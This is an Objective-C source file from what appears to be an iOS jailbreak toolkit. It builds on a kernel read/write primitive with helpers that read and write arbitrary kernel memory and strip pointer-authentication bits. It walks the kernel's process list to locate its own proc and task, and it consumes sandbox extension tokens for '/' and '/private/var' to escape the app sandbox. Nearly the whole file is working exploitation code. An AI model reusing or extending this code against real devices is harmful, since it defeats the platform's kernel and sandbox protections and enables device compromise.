// pump_kernel.m - see pump_kernel.h.  Ported from jinsb Kernel.m (GPL-3.0,
// 34306); the KRW session is opened by demo_run.m (krw_init) and closed by
// its ReleaseKRW(), so this file never calls krw_init/krw_deinit itself.
#import "pump_kernel.h"
#import "krw_ext.h"
#import "sandbox_token.h"

#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#include <unistd.h>
#include <dlfcn.h>
#include <sys/sysctl.h>

extern int64_t sandbox_extension_consume(const char *token);

static krw_log_block_t gPumpLog;
void app_log(const char *line) {
    if (!line) return;
    NSString *s = [NSString stringWithUTF8String:line];
    if (!s) return;
    krw_log_block_t log = gPumpLog;
    if (log) log(s);
    else NSLog(@"[pump] %@", s);
}
void RCDuoPumpSetLogger(krw_log_block_t logger) { gPumpLog = logger; }
static void PKLog(NSString *format, ...) NS_FORMAT_FUNCTION(1, 2);
static void PKLog(NSString *format, ...) {
    va_list ap; va_start(ap, format);
    NSString *s = [[NSString alloc] initWithFormat:format arguments:ap];
    va_end(ap);
    app_log(s.UTF8String);
}

static KRWProcessLayout gLayout;
static KRWInfo gInfo;
static uint64_t gProc, gTask;
static int gBulk;
static int gSocket;
static double gT0;

uint64_t fc_strip(uint64_t pointer) {
    register uint64_t x0 __asm__("x0") = pointer;
    __asm__(".long 0xdac147e0" : "+r"(x0));      // xpacd x0
    return x0;
}

// Same address guard as jinsb Kernel.m: a read of an address that is not
// kernel memory is a panic ("kaddr not in kernel"); only follow pointers that
// stay inside the image or around the heap anchor on 39-bit kernels.
static uint64_t gHeapAnchor;
int fc_kernel_39bit(void) { return (gInfo.kernelBase >> 40) == 0xffffff; }
static int addr_ok(uint64_t a) {
    uint64_t v = a | 0xff00000000000000ull;
    uint64_t base = gInfo.kernelBase | 0xff00000000000000ull;
    uint64_t heap = gHeapAnchor | 0xff00000000000000ull;
    if (v >= base - 0x4000000ull && v < base + 0x10000000ull) return 1;
    if (fc_kernel_39bit() && gHeapAnchor)
        return (v > heap ? v - heap : heap - v) < (96ull << 30);
    return v >= 0xfffffe0000000000ull && v < 0xfffffffffffff000ull;
}
int fc_kread(uint64_t address, void *out, uint32_t size) {
    if (!out || !size) return -1;
    if (!addr_ok(address) || !addr_ok(address + size - 1)) {
        static int said;
        if (said++ < 4)
            PKLog(@"[K] read of 0x%llx refused: not an address of kernel memory", address);
        return -1;
    }
    return krw_kreadbuf(address, out, size) == KRWStatusOK ? 0 : -1;
}
static int kptr(uint64_t p) {
    uint64_t u = p | 0x0f00000000000000ull;
    return u >= 0xfffffe0000000000ull && u < 0xfffffffffffff000ull;
}

int fc_kwrite64(const char *what, uint64_t address, uint64_t value, int live) {
    uint64_t old = 0, now = 0;
    if ((address & 7) || fc_kread(address, &old, 8)) {
        PKLog(@"[K] %s: cannot read 0x%llx", what, address);
        return -1;
    }
    if (old == value) return 0;
    for (int attempt = 0; attempt < 3; attempt++) {
        int s = !value ? krw_kzero64(address)
            : value > old ? krw_kmax64(address, value)
                         : krw_kwrite64_exact(address, value);
        if (s != KRWStatusOK) {
            PKLog(@"[K] %s: store at 0x%llx failed: %@",
                  what, address, krw_last_error());
            return -1;
        }
        if (live) return 0;
        for (int i = 0; i < 40; i++) {
            if (fc_kread(address, &now, 8)) return -1;
            if (now == value) return 0;
            usleep(5000);
        }
        PKLog(@"[K] %s: 0x%llx reads 0x%llx, wanted 0x%llx (was 0x%llx), attempt %d",
              what, address, now, value, old, attempt);
        old = now;
    }
    return -1;
}

// This process' proc: allproc, newest first (same walk as jinsb Kernel.m).
static uint64_t find_proc(void) {
    uint64_t p = 0;
    int32_t self = getpid();
    if (fc_kread(gLayout.allproc + gInfo.kernelSlide, &p, 8)) return 0;
    if (kptr(fc_strip(p))) gHeapAnchor = fc_strip(p);
    for (int i = 0; i < 4096 && (p = fc_strip(p)) && kptr(p); i++) {
        uint64_t next = 0;
        int32_t pid = -1;
        if (fc_kread(p, &next, 8) ||
            fc_kread(p + gLayout.procPidOffset, &pid, 4)) return 0;
        if (pid == self) return p;
        p = next;
    }
    return 0;
}
uint64_t fc_proc(void) { return gProc; }
uint64_t fc_task(void) { return gTask; }

int RCDuoPumpSessionRun(int (*hook)(void), krw_log_block_t logger) {
    gPumpLog = logger;
    if (!krw_is_ready()) {
        PKLog(@"[K] KRW is not initialized");
        return -1;
    }
    gInfo = krw_info();
    gSocket = 0;
    gBulk = 0;
    gHeapAnchor = 0;
    gProc = 0;
    gTask = 0;
    double t0 = CFAbsoluteTimeGetCurrent();
    gT0 = t0;
    int rc = -1;
    do {
        if (!krw_process_layout(&gLayout)) {
            PKLog(@"[K] RESULT: no process layout for this kernel (%@)", krw_ext_last_error());
            break;
        }
        NSString *why = nil;
        NSDictionary<NSString *, NSString *> *tokens =
            krw_sandbox_issue_tokens(@[@"/private/var", @"/"], logger, &why);
        int used = 0;
        for (NSString *path in tokens) {
            if (sandbox_extension_consume(tokens[path].UTF8String) >= 0) used++;
        }
        if (!used) {
            PKLog(@"[K] RESULT: no sandbox extension for the data volume (%@)", why);
            break;
        }
        PKLog(@"[K] %.1f s: read-write sandbox extensions: %d", CFAbsoluteTimeGetCurrent() - t0, used);
        PKLog(@"[K] %.1f s: kernel read/write ready (slide 0x%llx, %s carrier)",
              CFAbsoluteTimeGetCurrent() - t0, gInfo.kernelSlide,
              krw_ext_socket_carrier() ? "socket" : "ANE");
        if (!krw_ext_socket_carrier()) {
            int s = krw_kread_bulk_session_begin();
            if (s != KRWStatusOK) {
                PKLog(@"[K] RESULT: fast kernel reads are not available on this device (%@)", krw_last_error());
                break;
            }
            gBulk = 1;
        }
        uint64_t ro = 0, back = 0, task = 0;
        gProc = find_proc();
        for (int i = 0; i < 4 && !gProc; i++) {
            usleep(300000);
            gProc = find_proc();
        }
        if (!gProc ||
            fc_kread(gProc + gLayout.procROOffset, &ro, 8) ||
            fc_kread(fc_strip(ro), &back, 8) ||
            fc_kread(fc_strip(ro) + 8, &task, 8) ||
            ((fc_strip(back) ^ gProc) & 0x00ffffffffffffffull) ||
            !kptr(fc_strip(task))) {
            PKLog(@"[K] RESULT: own proc / task not found (proc 0x%llx ro 0x%llx task 0x%llx)", gProc, ro, task);
            break;
        }
        gTask = fc_strip(task);
        PKLog(@"[K] %.1f s: proc 0x%llx task 0x%llx", CFAbsoluteTimeGetCurrent() - t0, gProc, gTask);
        rc = hook ? hook() : -1;
        if (rc != 0) rc = -1;
        PKLog(@"[K] %.1f s: pump bootstrap %s", CFAbsoluteTimeGetCurrent() - t0, rc == 0 ? "done" : "failed");
    } while (0);
    if (gBulk) {
        int endStatus = krw_kread_bulk_session_end();
        gBulk = 0;
        if (endStatus != KRWStatusOK)
            PKLog(@"[K] warning: bulk read session end failed: %@", krw_last_error());
    }
    return rc;
}
